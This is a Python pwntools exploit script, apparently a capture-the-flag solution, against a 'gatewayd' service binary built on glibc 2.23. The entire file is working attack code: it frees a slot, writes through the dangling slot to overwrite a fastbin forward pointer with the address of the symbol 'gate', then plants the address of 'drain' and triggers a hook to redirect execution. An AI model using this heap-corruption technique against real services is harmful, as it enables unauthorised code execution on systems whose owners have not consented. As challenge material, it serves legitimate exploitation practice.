#!/usr/bin/env python3
"""Fastbin fd overwrite against gatewayd (glibc 2.23, no PIE, no tcache)."""

from __future__ import annotations

import argparse
from pathlib import Path

from pwn import ELF, context, process, remote, p64

ROOT = Path(__file__).resolve().parents[1]
context.binary = elf = ELF(str(ROOT / "handout" / "gateway"), checksec=False)
context.log_level = "info"


def cmd(io, line: bytes) -> None:
    io.sendlineafter(b"gatewayd> ", line)


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("host", nargs="?", default="127.0.0.1")
    ap.add_argument("port", nargs="?", type=int, default=5001)
    ap.add_argument("--local", action="store_true")
    args = ap.parse_args()

    gate = elf.sym["gate"]
    drain = elf.sym["drain"]

    io = process(context.binary.path) if args.local else remote(args.host, args.port)

    cmd(io, b"OPEN 0")
    cmd(io, b"OPEN 1")
    cmd(io, b"CLOSE 0")
    cmd(io, b"WRITE 0")
    io.sendafter(b"300 WRITE 0 96", p64(gate))

    cmd(io, b"OPEN 2")
    cmd(io, b"OPEN 3")
    cmd(io, b"WRITE 3")
    io.sendafter(b"300 WRITE 3 96", p64(drain))

    cmd(io, b"HOOK")
    print(io.recvrepeat(timeout=1).decode(errors="replace"))
    io.close()


if __name__ == "__main__":
    main()
